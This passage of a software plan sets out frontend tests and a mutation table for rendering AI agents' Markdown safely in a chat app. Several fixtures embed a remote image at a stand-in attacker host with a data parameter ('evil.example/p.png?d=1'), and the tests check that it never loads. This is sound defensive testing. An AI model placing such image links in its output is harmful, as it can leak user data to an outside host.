  mime: 'text/markdown', size_bytes: 1, created_by: 'agent', created_at: 1, supersedes: null,
  _pinned_from_project: false,
};

const THREAD: WardRoomThread = {
  id: 'bf1140-ward', channel_id: 'bf1140-channel', author_id: 'agent-1', title: 'Report', body: TEXT, created_at: 0,
  last_activity: 0, pinned: false, locked: false, thread_mode: 'discuss', max_responders: 0, reply_count: 0,
  net_score: 0, author_callsign: 'Aria', channel_name: 'general', target_agent_id: 'agent-1',
};

function resetStore(): void {
  useStore.setState({
    chatHistory: [],
    wardRoomView: 'channels', wardRoomActiveChannel: null, wardRoomActiveThread: null, wardRoomThreadDetail: null,
    wardRoomDmChannels: [], wardRoomDmPending: null,
    activeThreadId: null, chatThreads: new Map(), artifactsByThread: new Map(), selectedArtifactId: null,
  });
}

/** The text is on screen, its image is not an `<img>`, and the link that stands for it opens in a new tab. */
async function expectSafeText(): Promise<HTMLElement> {
  expect((await screen.findByText('bold')).tagName).toBe('STRONG');
  expect(document.querySelectorAll('img[src*="evil.example"]')).toHaveLength(0);
  const link = screen.getByRole('link', { name: 'chart' });
  expect(link).toHaveAttribute('href', REMOTE);
  expect(link).toHaveAttribute('target', '_blank');
  return link.closest('p')!;
}

beforeEach(() => {
  localStorage.clear();
  resetStore();
  vi.stubGlobal('fetch', vi.fn(async (input: RequestInfo | URL) => {
    const url = String(input);
    if (url.endsWith('/content')) {
      return {
        ok: true, status: 200,
        headers: { get: (key: string) => (key.toLowerCase() === 'content-type' ? 'text/markdown' : null) },
        blob: async () => new Blob([TEXT], { type: 'text/markdown' }),
      };
    }
    const body = url.includes('/artifacts')
      ? { thread_id: ARTIFACT.thread_id, artifacts: [ARTIFACT] }
      : { response: '', mentions: [], per_agent_replies: [] };
    return { ok: true, status: 200, json: async () => body, text: async () => JSON.stringify(body) };
  }));
});

afterEach(() => {
  cleanup();
  resetStore();
  localStorage.clear();
  vi.unstubAllGlobals();
});

describe('BF-1140 the surfaces', () => {
  it('S-1 the main chat: an agent text is safe and keeps its line break, and his own stays as he typed it', async () => {
    useStore.setState({
      chatHistory: [
        { id: 'bf1140-1', role: 'agent', text: TEXT, timestamp: 1 },
        { id: 'bf1140-2', role: 'user', text: '**mine**', timestamp: 2 },
      ],
    });
    render(<IntentSurface />);
    fireEvent.click(screen.getByText(/Ask ProbOS/));

    expect((await expectSafeText()).querySelectorAll('br')).toHaveLength(1);
    expect(screen.getByText('**mine**')).toBeInTheDocument();
  });

  it('S-2 the first post of a Ward Room thread is safe', async () => {
    useStore.setState({ wardRoomActiveThread: THREAD.id, wardRoomThreadDetail: { thread: THREAD, posts: [] } });
    render(<WardRoomThreadDetail />);

    await expectSafeText();
  });

  it('S-3 a Markdown artifact is safe, and its line break flows', async () => {
    useStore.setState({
      activeThreadId: ARTIFACT.thread_id,
      chatThreads: new Map([[ARTIFACT.thread_id, {
        id: ARTIFACT.thread_id, title: 'T', participants: ['a'], created_at: 1, last_active_at: 1,
      }]]),
      artifactsByThread: new Map([[ARTIFACT.thread_id, [ARTIFACT]]]),
      selectedArtifactId: ARTIFACT.id,
      artifactDrawerCollapsed: false,
    });
    render(<ArtifactDrawer />);

    expect((await expectSafeText()).querySelectorAll('br')).toHaveLength(0);
  });
});
```

### Slice test files

**TB-1.** New file `ui/src/components/profile/__tests__/ProfileChatTab.safeText.ad1202.test.tsx`:

```tsx
/** AD-1202, the safe rich content slice (#1142, #2034 F3): an agent's text in a crew room is formatted through the shared
 *  component. The real ProfileChatTab, row, cards and store, and the real stripping of Markdown for speech; the network,
 *  the playback of speech and the microphone are doubles, and react-markdown
 *  is wrapped only to count how often a text is read. */
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

const mocks = vi.hoisted(() => ({ speak: vi.fn() }));

vi.mock('react-markdown', async (importOriginal) => {
  const actual = await importOriginal<typeof import('react-markdown')>();
  return { ...actual, default: vi.fn(actual.default) };
});

vi.mock('../../../audio/voice', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../../../audio/voice')>();
  return {
    ...actual, // `stripMarkdownForSpeech` is the real one: C-5 reads what production hands to speech
    flushSpeechQueue: vi.fn(),
    getServerVoiceCatalogue: vi.fn(async () => null),
    speakResponse: mocks.speak,
    onSpeechEvent: vi.fn(() => () => {}),
    prewarmTts: vi.fn(),
  };
});

vi.mock('../../../audio/speechInput', () => ({
  isSpeechRecognitionSupported: () => true,
  startListening: vi.fn(),
  stopListening: vi.fn(),
}));

vi.mock('../MeetingView', () => ({ MeetingView: () => null }));

import Markdown from 'react-markdown';
import { ProfileChatTab } from '../ProfileChatTab';
import { useStore } from '../../../store/useStore';
import type { ArtifactView } from '../../../store/useStore';
import type { Agent, AgentProfileMessage } from '../../../store/types';

const AGENT = 'ad1202-agent';
const THREAD = 'ad1202-thread';
const REMOTE = 'https://evil.example/p.png?d=1';
const REPLY = '**Done.**\nNext.';

const NOTES: ArtifactView = {
  id: 'ad1202-notes', thread_id: THREAD, name: 'notes.md', version: 1, content_hash: 'h', mime: 'text/markdown',
  size_bytes: 1, created_by: AGENT, created_at: 1, supersedes: null, _pinned_from_project: false,
};
const CHOICE: ArtifactView = {
  ...NOTES, id: 'ad1202-choice', name: 'a2ui-choice-1.json', mime: 'application/json',
};
const CHOICE_SPEC = JSON.stringify({ kind: 'choice', prompt: 'Which plan?', options: ['Alpha', 'Beta'] });

function resetStore(): void {
  useStore.setState({
    activeProfileAgent: null, activeProfileThreadId: null, activeThreadId: null, agents: new Map(),
    agentConversations: new Map(), threadIdByAgent: new Map(), chatThreads: new Map(), threadMessages: new Map(),
    composerDrafts: new Map(), artifactsByThread: new Map(), selectedArtifactId: null, artifactDrawerCollapsed: false,
    typingAgent: null,
    voiceEnabled: false,
  });
}

function answer(body: Record<string, unknown>): Response {
  return { ok: true, status: 200, json: async () => body, text: async () => JSON.stringify(body) } as unknown as Response;
}

function say(role: AgentProfileMessage['role'], text: string): void {
  useStore.getState().addAgentMessage(AGENT, role, text);
}

async function openChat(threadId?: string): Promise<HTMLElement> {
  render(<ProfileChatTab agentId={AGENT} threadId={threadId} />);
  const log = await screen.findByTestId('chat-transcript');
  await act(async () => { for (let i = 0; i < 20; i += 1) await Promise.resolve(); });
  return log;
}

beforeEach(() => {
  localStorage.clear();
  mocks.speak.mockClear();
  vi.mocked(Markdown).mockClear();
  if (!(Element.prototype as unknown as { scrollIntoView?: unknown }).scrollIntoView) {
    (Element.prototype as unknown as { scrollIntoView: () => void }).scrollIntoView = () => {};
  }
  resetStore();
  useStore.setState({
    agents: new Map([[AGENT, {
      id: AGENT, agentType: 'crew', callsign: 'Vex', displayName: '', pool: 'bridge', state: 'active', confidence: 1,
      trust: 0.5, tier: 'domain', isCrew: true, position: [0, 0, 0] as [number, number, number],
    } as Agent]]),
  });
  vi.stubGlobal('fetch', vi.fn((input: RequestInfo | URL, init?: RequestInit) => {
    const url = String(input);
    // The thread's rows are the ones the case wrote, so this read does not answer.
    if (/^\/api\/threads\/[^/]+\/messages/.test(url)) return new Promise<Response>(() => {});
    if (url.endsWith('/chat') && init?.method === 'POST') return Promise.resolve(answer({ response: REPLY }));
    if (url.endsWith('/chat/history')) return Promise.resolve(answer({ memories: [] }));
    if (url.startsWith(`/api/artifacts/thread/${THREAD}`)) {
      return Promise.resolve(answer({ thread_id: THREAD, artifacts: [NOTES, CHOICE] }));
    }
    if (url === `/api/artifacts/${CHOICE.id}/content`) {
      return Promise.resolve({
        ok: true, status: 200, headers: new Headers({ 'content-type': 'application/json' }),
        blob: async () => new Blob([CHOICE_SPEC], { type: 'application/json' }),
      } as unknown as Response);
    }
    return Promise.resolve(answer({}));
  }));
});

afterEach(() => {
  cleanup();
  resetStore();
  localStorage.clear();
  vi.unstubAllGlobals();
});

describe('AD-1202 safe rich content in a crew room', () => {
  it('C-1 an agent reply is formatted, and its remote image is a link', async () => {
    say('agent', `**Ready.** Two checks:\n\n- hull\n- reactor\n\n![chart](${REMOTE})`);
    const log = await openChat();

    expect(within(log).getByText('Ready.').tagName).toBe('STRONG');
    expect(within(log).getAllByRole('listitem')).toHaveLength(2);
    expect(log.querySelectorAll('img[src*="evil.example"]')).toHaveLength(0);
    const link = within(log).getByRole('link', { name: 'chart' });
    expect(link).toHaveAttribute('href', REMOTE);
    expect(link).toHaveAttribute('target', '_blank');
  });

  it('C-2 his own text and a system note stay as they were written', async () => {
    say('user', '**mine**');
    say('system', '**note**');
    const log = await openChat();

    expect(within(log).getByText('**mine**')).toBeInTheDocument();
    expect(within(log).getByText('**note**')).toBeInTheDocument();
    expect(log.querySelector('strong')).toBeNull();
  });

  it('C-3 the stubs between formatted lines are still cards that work, in their place', async () => {
    useStore.setState({
      chatThreads: new Map([[THREAD, {
        id: THREAD, title: 'T', participants: ['captain', AGENT], created_at: 1, last_active_at: 1, metadata: {},
      }]]),
      artifactDrawerCollapsed: true,
    });
    useStore.getState().setThreadMessages(THREAD, [{
      id: 'm1', role: 'agent', authorId: AGENT, callsign: 'Vex', timestamp: 1,
      text: '**Before**\n\n[Artifact: notes.md v1 - 3 lines, text/markdown]\n\n[A2UI: a2ui-choice-1.json v1 - choice]\n3. after',
    }]);
    const log = await openChat(THREAD);

    // Premises: both cards are ready. While they load they hold the same test ids, and cannot be used.
    await waitFor(() => expect(within(log).getByTestId('artifact-card')).toBeEnabled());
    const beta = await within(log).findByRole('button', { name: 'Beta' });
    const card = within(log).getByTestId('artifact-card');
    const choice = within(log).getByTestId('a2ui-choice-card');
    expect(choice).toContainElement(beta);

    const before = within(log).getByText('Before');
    const after = within(log).getByText('after');
    expect(before.tagName).toBe('STRONG');
    expect(after.closest('ol')).toHaveAttribute('start', '3');
    const inOrder = [before, card, choice, after];
    for (let i = 1; i < inOrder.length; i += 1) {
      expect(inOrder[i - 1].compareDocumentPosition(inOrder[i]) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    }
    // The blank line between the two cards is left out: nothing stands between them.
    expect(card.parentElement!.nextElementSibling).toContainElement(choice);

    fireEvent.click(card);
    expect(useStore.getState().selectedArtifactId).toBe(NOTES.id);
    expect(useStore.getState().artifactDrawerCollapsed).toBe(false);

    fireEvent.click(beta);
    expect(await within(log).findByText('Done.')).toBeInTheDocument(); // the pick was sent, and its answer is shown
    const sent = vi.mocked(fetch).mock.calls
      .find(([url, init]) => String(url).endsWith('/chat') && init?.method === 'POST');
    expect(JSON.parse(String(sent?.[1]?.body))).toMatchObject({ message: 'Beta', thread_id: THREAD });
    expect(useStore.getState().threadMessages.get(THREAD))
      .toContainEqual(expect.objectContaining({ role: 'user', text: 'Beta' }));
  });

  it('C-4 a keystroke in the composer does not read the replies on screen again', async () => {
    // The rows stay mounted and their texts do not change. A new mount would read them again; no case pins that.
    say('agent', 'one');
    say('agent', 'two');
    say('agent', 'three');
    await openChat();
    const read = vi.mocked(Markdown).mock.calls.length;
    expect(read).toBeGreaterThanOrEqual(3); // premise: the three replies go through the component

    const input = screen.getByPlaceholderText('Message...');
    fireEvent.change(input, { target: { value: 'h' } });
    fireEvent.change(input, { target: { value: 'he' } });

    expect(input).toHaveValue('he'); // premise: the tab was rendered again
    expect(vi.mocked(Markdown).mock.calls).toHaveLength(read);
  });

  it('C-5 a reply that arrives is formatted, its stored text is as received, and speech gets what it got before', async () => {
    useStore.setState({ voiceEnabled: true });
    const log = await openChat();
    const input = screen.getByPlaceholderText('Message...');
    fireEvent.change(input, { target: { value: 'status' } });
    fireEvent.keyDown(input, { key: 'Enter' });

    const done = await within(log).findByText('Done.');
    expect(done.tagName).toBe('STRONG');
    expect(done.closest('p')!.querySelectorAll('br')).toHaveLength(1);
    const rows = useStore.getState().agentConversations.get(AGENT)?.messages ?? [];
    expect(rows[rows.length - 1]).toMatchObject({ role: 'agent', text: REPLY });
    await waitFor(() => expect(mocks.speak).toHaveBeenCalledTimes(1));
    expect(mocks.speak.mock.calls[0][0]).toBe('Done.\nNext.'); // what stripMarkdownForSpeech makes of it, as on the base
  });
});
```

**TB-2.** New file `ui/src/components/wardroom/__tests__/WardRoomReplies.safeText.ad1202.test.tsx`:

```tsx
/** AD-1202, the safe rich content slice (#1142, #2034 F3): the replies of a Ward Room thread keep their lines and lists,
 *  and load no remote image. The real thread view, posts and store; the network is the only double. */
import { cleanup, render, screen } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import { WardRoomThreadDetail } from '../WardRoomThreadDetail';
import { useStore } from '../../../store/useStore';
import type { WardRoomPost, WardRoomThread } from '../../../store/types';

const THREAD_ID = 'ad1202-thread';
const REMOTE = 'https://evil.example/p.png?d=1';

const THREAD: WardRoomThread = {
  id: THREAD_ID, channel_id: 'ad1202-channel', author_id: 'agent-1', title: 'Report', body: '', created_at: 0,
  last_activity: 0, pinned: false, locked: false, thread_mode: 'discuss', max_responders: 0, reply_count: 3,
  net_score: 0, author_callsign: 'Aria', channel_name: 'general', target_agent_id: 'agent-1',
};

function post(id: string, over: Partial<WardRoomPost>): WardRoomPost {
  return {
    id, thread_id: THREAD_ID, parent_id: null, author_id: 'agent-1', body: '', created_at: 0, edited_at: null,
    deleted: false, delete_reason: '', deleted_by: '', net_score: 0, author_callsign: 'Aria', ...over,
  };
}

const POSTS: WardRoomPost[] = [
  post('p1', {
    body: 'First line\nSecond line\n\n- hull\n- reactor', created_at: 1,
    children: [post('p2', { parent_id: 'p1', body: `![chart](${REMOTE})`, created_at: 2 })],
  }),
  post('p3', { author_id: 'captain', author_callsign: 'Captain', body: '**mine**', created_at: 3 }),
];

beforeEach(() => {
  vi.stubGlobal('fetch', vi.fn(async () => ({ ok: true, status: 200, json: async () => ({}), text: async () => '{}' })));
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
  useStore.setState({
    wardRoomView: 'channels', wardRoomActiveChannel: null, wardRoomActiveThread: null, wardRoomThreadDetail: null,
    wardRoomDmChannels: [], wardRoomDmPending: null,
  });
});

describe('AD-1202 safe rich content in Ward Room replies', () => {
  it.each(['channels', 'dm-detail'] as const)('W-1 replies keep lines and lists, load no image, and his own is formatted: %s', (view) => {
    useStore.setState({
      wardRoomView: view, wardRoomActiveChannel: 'ad1202-channel', wardRoomActiveThread: THREAD_ID,
      wardRoomThreadDetail: { thread: THREAD, posts: POSTS }, wardRoomDmChannels: [], wardRoomDmPending: null,
    });
    render(<WardRoomThreadDetail />);

    expect(screen.getByText(/First line/).querySelectorAll('br')).toHaveLength(1);
    expect(screen.getAllByRole('listitem')).toHaveLength(2);
    expect(document.querySelectorAll('img[src*="evil.example"]')).toHaveLength(0);
    expect(screen.getByRole('link', { name: 'chart' })).toHaveAttribute('target', '_blank');
    expect(screen.getByText('mine').tagName).toBe('STRONG');
  });
});
```

**TB-3** (`ui/src/components/profile/__tests__/ProfileChatTab.a2ui.test.tsx`)

```
<<<<<<< SEARCH
    // Explicit artifact opening adds a fourth argument; resolved-thread and A2UI send routing stay intact.
    expect(profileChatSource).toContain(
      'renderMessageBodyWithArtifacts(item.msg.text, activeThreadId, (opt) => sendText(opt), onArtifactOpen)',
    );
=======
    // Explicit artifact opening adds a fourth argument; resolved-thread and A2UI send routing stay intact.
    // AD-1202 (#2034 F3) adds a fifth: only an agent's row is rendered as Markdown.
    expect(profileChatSource).toContain(
      "renderMessageBodyWithArtifacts(item.msg.text, activeThreadId, (opt) => sendText(opt), onArtifactOpen, item.msg.role === 'agent')",
    );
>>>>>>> REPLACE
```

### BF-1141 test block

**TC-1** (`ui/src/components/profile/__tests__/ProfileChatTab.bf664.test.tsx`)

```
<<<<<<< SEARCH
describe('BF-664 mounted load, context, visibility, and cleanup', () => {
=======
describe('BF-1141 (#2034 F360): the transcript stays at its end when its box changes size', () => {
  type Observed = { fire: () => void; targets: Element[]; live: boolean };
  let observed: Observed[];

  const watching = (element: Element): boolean => observed.some((o) => o.live && o.targets.includes(element));

  function resize(element: HTMLElement, clientHeight: number): void {
    metricClientHeight = clientHeight;
    act(() => {
      for (const o of observed) if (o.live && o.targets.includes(element)) o.fire();
    });
  }

  /** A browser's setter: the position stops at the end of the content. The writes are recorded as they were asked for. */
  function clampScrollTop(): void {
    Object.defineProperty(HTMLElement.prototype, 'scrollTop', {
      configurable: true,
      get(this: HTMLElement) { return scrollPositions.get(this) ?? 0; },
      set(this: HTMLElement, value: number) {
        scrollPositions.set(this, Math.max(0, Math.min(value, metricScrollHeight - metricClientHeight)));
        scrollTopWrites.push({ element: this, value });
      },
    });
  }

  beforeEach(() => {
    observed = [];
    vi.stubGlobal('ResizeObserver', class {
      private readonly record: Observed;
      constructor(callback: ResizeObserverCallback) {
        this.record = { fire: () => callback([], this as unknown as ResizeObserver), targets: [], live: true };
        observed.push(this.record);
      }
      observe(target: Element): void { this.record.targets.push(target); }
      unobserve(): void {}
      disconnect(): void { this.record.live = false; }
    });
  });

  it('T-1 a view at its end goes to the new end, each time the box gets shorter', async () => {
    seedActiveThread('thread-shrink', mkMessages(20, 'shrink'));
    render(<ProfileChatTab agentId={AGENT_ID} threadId="thread-shrink" />);
    const transcript = await screen.findByTestId('chat-transcript') as HTMLElement;
    setScrollPosition(transcript, 1_500);

    scrollTopWrites = [];
    resize(transcript, 429);
    expect(scrollTopWrites).toEqual([{ element: transcript, value: 2_000 }]);

    scrollPositions.set(transcript, 1_571);
    scrollTopWrites = [];
    resize(transcript, 333);
    expect(scrollTopWrites).toEqual([{ element: transcript, value: 2_000 }]);
  });

  it('T-2 a view he has scrolled up is left alone', async () => {
    seedActiveThread('thread-up', mkMessages(20, 'up'));
    render(<ProfileChatTab agentId={AGENT_ID} threadId="thread-up" />);
    const transcript = await screen.findByTestId('chat-transcript') as HTMLElement;
    setScrollPosition(transcript, 100);
    expect(watching(transcript)).toBe(true); // premise: a resize would be heard

    scrollTopWrites = [];
    resize(transcript, 333);
    expect(scrollTopWrites).toHaveLength(0);
  });

  it('T-3 the observer follows the box when the transcript is hidden, shown again and closed', async () => {
    seedActiveThread('thread-again', mkMessages(20, 'again'), true);
    const view = render(<ProfileChatTab agentId={AGENT_ID} threadId="thread-again" />);
    const first = await screen.findByTestId('chat-transcript') as HTMLElement;
    expect(watching(first)).toBe(true);

    act(() => { useStore.setState({ meetingChatVisible: false }); });
    expect(watching(first)).toBe(false);

    act(() => { useStore.setState({ meetingChatVisible: true }); });
    const second = screen.getByTestId('chat-transcript') as HTMLElement;
    expect(second).not.toBe(first);
    scrollTopWrites = [];
    resize(second, 333);
    expect(scrollTopWrites).toEqual([{ element: second, value: 2_000 }]);

    view.unmount();
    expect(watching(second)).toBe(false);
  });

  it('T-4 without ResizeObserver the chat still opens at its end', async () => {
    vi.stubGlobal('ResizeObserver', undefined);
    seedActiveThread('thread-none', mkMessages(20, 'none'));
    render(<ProfileChatTab agentId={AGENT_ID} threadId="thread-none" />);
    const transcript = await screen.findByTestId('chat-transcript') as HTMLElement;
    expect(transcript.scrollTop).toBe(2_000);
  });

  it('T-5 the scroll event of our own move does not end the following when the box has shrunk again', async () => {
    clampScrollTop();
    seedActiveThread('thread-late', mkMessages(20, 'late'));
    render(<ProfileChatTab agentId={AGENT_ID} threadId="thread-late" />);
    const transcript = await screen.findByTestId('chat-transcript') as HTMLElement;

    // A browser's order: the box shrinks, the event of the last move arrives (100 px short now), the observer runs. The
    // last move is the jump that opened the chat, and then the observer's own.
    for (const height of [400, 300]) {
      metricClientHeight = height;
      fireEvent.scroll(transcript);
      scrollTopWrites = [];
      resize(transcript, height);
      expect(scrollTopWrites).toEqual([{ element: transcript, value: 2_000 }]);
    }
  });

  it('T-6 his own scroll in that gap is judged by the box as it is, and he is followed again at the end', async () => {
    clampScrollTop();
    seedActiveThread('thread-reader', mkMessages(20, 'reader'));
    render(<ProfileChatTab agentId={AGENT_ID} threadId="thread-reader" />);
    const transcript = await screen.findByTestId('chat-transcript') as HTMLElement;

    metricClientHeight = 400;
    setScrollPosition(transcript, 1_450); // he scrolls up, to 150 px from the end, before the observer runs
    scrollTopWrites = [];
    resize(transcript, 400);
    resize(transcript, 500); // 50 px from the end now, with no scroll event
    resize(transcript, 400);
    expect(scrollTopWrites).toHaveLength(0);

    resize(transcript, 500);
    setScrollPosition(transcript, 1_500); // back at the end, at the position where the chat opened
    resize(transcript, 400);
    expect(scrollTopWrites).toEqual([{ element: transcript, value: 2_000 }]);
  });

  it('T-7 the scroll event of a jump does not end the following when the observer never saw that size', async () => {
    clampScrollTop();
    seedActiveThread('thread-one', mkMessages(20, 'one'));
    useStore.setState({
      chatThreads: new Map([
        ['thread-one', mkThread('thread-one')],
        ['thread-two', mkThread('thread-two')],
      ]),
    });
    useStore.getState().setThreadMessages('thread-two', mkMessages(20, 'two'));
    const view = render(<ProfileChatTab agentId={AGENT_ID} threadId="thread-one" />);
    const transcript = await screen.findByTestId('chat-transcript') as HTMLElement;
    resize(transcript, 300); // the last size the observer sees

    metricClientHeight = 500;
    view.rerender(<ProfileChatTab agentId={AGENT_ID} threadId="thread-two" />);
    expect(transcript.scrollTop).toBe(1_500); // premise: the jump went to the end of the larger box

    metricClientHeight = 400;
    fireEvent.scroll(transcript); // the jump's event, 100 px short now
    scrollTopWrites = [];
    resize(transcript, 400);
    expect(scrollTopWrites).toEqual([{ element: transcript, value: 2_000 }]);
  });
});

describe('BF-664 mounted load, context, visibility, and cleanup', () => {
>>>>>>> REPLACE
```

## 5. Enumeration

All searches at `30ef06548` over `ui/src`, tests excluded unless named.

**Ways to turn text into elements.** Pattern: `react-markdown|dangerouslySetInnerHTML|innerHTML|srcDoc|remark-gfm|rehype|<Markdown|<ReactMarkdown|DOMParser|insertAdjacentHTML`

| Place | What | After |
|---|---|---|
| IS:5, 1179 | main chat, agent and system rows | the component |
| WT:2, 315 | a thread's first post | the component |
| AV:15, 221 | a Markdown artifact, in the drawer and in `WorkspaceFilesRail` | the component, as a document |
| AV:208 | converted DOCX through DOMPurify | unchanged |
| `EntryReader.tsx` | its own small renderer, no such call | unchanged |

**`<img>` in a component.** Pattern: `<img|<video|<iframe` over `ui/src/components` and `ui/src/mcpApps`. AV:172 (an image artifact), AV:182 (`text/uri-list`), IS:2338 (his own attachments) and `BrowserStreamPanel.tsx:146, 183` (the browser workstation) draw images. The iframes and videos are `McpAppFrame.tsx:46`, AV:193 (a PDF), `BrowserWorkstation.tsx:941`, `CameraPreviewPanel.tsx:268` and `MeetingView.tsx:284`. None is made from Markdown, and none changes.

**Agent text in crew rooms and quarters.** `renderMessageBodyWithArtifacts` is defined at PT:272 and called only at PT:2912. `ChatMessageRow` is mounted in production only at PT:2901. PT is mounted by `AgentProfilePanel`, `CompactApp` and `MobileShell`, so 1:1 chats, rooms and calls share the one row.

**Ward Room text.** WP is mounted at WT:341 (DM, flat), WT:344 (channel) and by itself for nested replies (WP:118). Plain previews, which stay plain: `WardRoomPanel.tsx:56`, `BridgeCommunications.tsx:154`, `ProfileInfoTab.tsx:355`.

**Who sets `pinnedToBottomRef` or scrolls:** PT:1597, 1641-1658 and 2882. C-1 adds one reader, the observer. The jump at 1641-1658 and the observer both move the view through `goToEnd`, which keeps the position it reached, and the scroll handler at 2882 compares its event with it. Two moves are not kept: the smooth scroll, and its fallback for a browser without `scrollTo`. The jump's `scrollIntoView` runs only when there is no box.

**Tests**

| Test | Fate | Why |
|---|---|---|
| `ProfileChatTab.a2ui`, "passes (opt) => sendText(opt)" | ported (TB-3) | it pins the exact call |
| `ProfileChatTab.a2ui`, the stub order and the kinds | kept | both stub tests stay in PT, in the same order |
| `ArtifactDrawer.markdown-render` | kept | `# Hello World` is still an `<h1>` |
| `WardRoomPostItem`, `WardRoomPosts.crewScope.f266` | kept | they find bodies by their text, now in a `<p>` |
| `ProfileChatTab.metadata`, `ChatMessageRow`, `InlineCapabilityApproval` | kept | the row does not change |
| `ProfileChatTab.ad1075`, `threadTranscript` | kept | they read PT's source (`ad1075.test.tsx:15`, `threadTranscript.test.tsx:578`). The smooth-scroll line does not change, and `el.scrollTop = el.scrollHeight` is now in `goToEnd` (by reading) |
| `ProfileChatTab.voicewave`, `ad1062`, `audioControl`, `audio/voice.balancedEnd` | kept | they read PT's source; no pinned line changes (by reading) |
| `ProfileChatTab.bf664`, `ad984b` | kept, `bf664` extended | |
| `Pwa` | kept | it reads IX's viewport line, which does not change |
| the `IntentSurface*` files, `BuildReview.bf978`, `BuildQueueApprove.bf937` | kept | none reads an element inside the Markdown (by reading) |

No unit test pins the bubble's `pre-wrap`: a search for `pre-wrap|whiteSpace` over the test files names other components only.

## 6. Mutation table

33 rows. Each `old` is one line and occurs once in its file on the final tree, ignoring leading spaces. "(none)" removes the line. Killers are by reading. A named case fails with its row applied; others may fail too. A case with several runs is named without a label only when all its runs fail. Report a survivor to the Architect and do not weaken a test. Each mutant compiles under this tree's `strict` settings, by reading. A red that comes from a type or transform error is not a kill: report that row too. In rows 2, 3 and 5, `\|` stands for `|`.

| Row | Part | File | `old` | `new` | Killed by |
|---|---|---|---|---|---|
| 1 | 1140 | AM | `return linked ? link.children : [link];` | `return [link];` | M-5 |
| 2 | 1140 | AM | `if (child.type === 'image' \|\| child.type === 'imageReference') {` | `if (child.type === 'image') {` | M-1 [full, collapsed and shortcut reference] |
| 3 | 1140 | AM | `if (child.type === 'image' \|\| child.type === 'imageReference') {` | `if (['imageReference'].includes(child.type)) {` | M-1 [inline, protocol-relative, on the vessel], M-2, M-4, M-5, M-9 [inside an image, inside a linked image], M-10, S-1, S-2, S-3, C-1, W-1 |
| 4 | 1140 | AM | `rewrite(child, keepBreaks, linked);` | (none) | M-1, M-2, M-4, M-5, M-9 [a line feed, a carriage return and a line feed, inside bold, inside an image, inside a linked image], M-10, S-1, S-2, S-3, C-1, C-5, W-1 |
| 5 | 1140 | AM | `const words: MarkdownNode = { type: 'text', value: child.alt?.trim() \|\| 'image' };` | `const words: MarkdownNode = { type: 'text', value: child.alt ?? '' };` | M-4 |
| 6 | 1140 | AM | `if (keepBreaks && child.type === 'text' && child.value) {` | `if (child.type === 'text' && child.value) {` | M-10, S-3 |
| 7 | 1140 | AM | `if (keepBreaks && child.type === 'text' && child.value) {` | `if (!keepBreaks && child.type === 'text' && child.value) {` | M-9 [a line feed, a carriage return and a line feed, inside bold, inside an image, inside a linked image], M-10, S-1, S-3, C-5, W-1 |
| 8 | 1140 | AM | `a: ({ href, title, children }) => (href` | `a: ({ href, title, children }) => (true` | M-2, M-7 |
| 9 | 1140 | AM | `? <a href={href} title={title} target="_blank" rel="noopener noreferrer" style={{ color: LINK }}>{children}</a>` | `? <a href={href} title={title} style={{ color: LINK }}>{children}</a>` | M-6, S-1, S-2, S-3, C-1, W-1 |
| 10 | 1140 | AM | `ol: ({ start, children }) => <ol start={start} style={LIST}>{children}</ol>,` | `ol: ({ children }) => <ol style={LIST}>{children}</ol>,` | M-8, C-3 |
| 11 | 1140 | AM | `const ROOT: CSSProperties = { ...STACK, whiteSpace: 'normal', overflowWrap: 'anywhere' };` | `const ROOT: CSSProperties = { ...STACK, overflowWrap: 'anywhere' };` | M-11 |
| 12 | 1140 | AM | `overflowX: 'auto', whiteSpace: 'pre', overflowWrap: 'normal',` | `whiteSpace: 'pre', overflowWrap: 'normal',` | M-12 |
| 13 | 1140 | AM | `code: ({ children }) => (String(children).endsWith('\n')` | `code: ({ children }) => (false` | M-12 |
| 14 | 1140 | AM | `export const AgentMarkdown = memo(AgentMarkdownBody);` | `export const AgentMarkdown = AgentMarkdownBody;` | M-13, C-4 |
| 15 | 1140 | IX | `<meta http-equiv="x-dns-prefetch-control" content="off" />` | (none) | M-14 |
| 16 | 1140 | IS | `{msg.role === 'user' ? msg.text : <AgentMarkdown text={msg.text} />}` | `{<AgentMarkdown text={msg.text} />}` | S-1 |
| 17 | 1140 | AV | `<AgentMarkdown text={content.text} asDocument />` | `<AgentMarkdown text={content.text} />` | S-3 |
| 18 | 1140 | WT | `<AgentMarkdown text={thread.body} />` | `{thread.body}` | S-2 |
| 19 | slice | WP | `<AgentMarkdown text={post.body} />` | `{post.body}` | W-1 |
| 20 | slice | PT | `endRun(); // the lines before this card` | (none) | C-3 |
| 21 | slice | PT | `endRun(); // the lines after the last card` | (none) | C-1, C-3, C-4, C-5 |
| 22 | slice | PT | `body={renderMessageBodyWithArtifacts(item.msg.text, activeThreadId, (opt) => sendText(opt), onArtifactOpen, item.msg.role === 'agent')}` | the same line with `item.msg.role !== 'user'` | C-2 (the system note) |
| 23 | slice | PT | the same line as row 22 | the same line with `item.msg.role !== 'system'` | C-2 (his own text) |
| 24 | 1141 | PT | `if (pinnedToBottomRef.current) goToEnd(box);` | `goToEnd(box);` | T-2, T-6 |
| 25 | 1141 | PT | `if (pinnedToBottomRef.current) goToEnd(box);` | (none) | T-1, T-3, T-5, T-6 (its last assertion), T-7 |
| 26 | 1141 | PT | `}, [showTranscript]);` | `}, []);` | T-3 |
| 27 | 1141 | PT | `return () => observer.disconnect();` | (none) | T-3 |
| 28 | 1140 | AM | `rewrite(link, keepBreaks);` | (none) | M-9 [inside an image, inside a linked image] |
| 29 | 1141 | PT | `const isOurMove = box !== null && box.scrollTop === movedToRef.current;` | `const isOurMove = false;` | T-5, T-7 |
| 30 | 1141 | PT | `movedToRef.current = null; // the next event is another move` | (none) | T-6 (its last assertion) |
| 31 | 1141 | PT | `movedToRef.current = el.scrollTop; // read back: the browser stops at the end of the content` | `movedToRef.current = el.scrollHeight;` | T-5, T-7 |
| 32 | 1141 | PT | `if (el) goToEnd(el);` | `if (el) el.scrollTop = el.scrollHeight;` | T-5 (its first late event), T-7 |
| 33 | 1141 | PT | `if (pinnedToBottomRef.current) goToEnd(box);` | `if (pinnedToBottomRef.current) box.scrollTop = box.scrollHeight;` | T-5 (its second late event) |

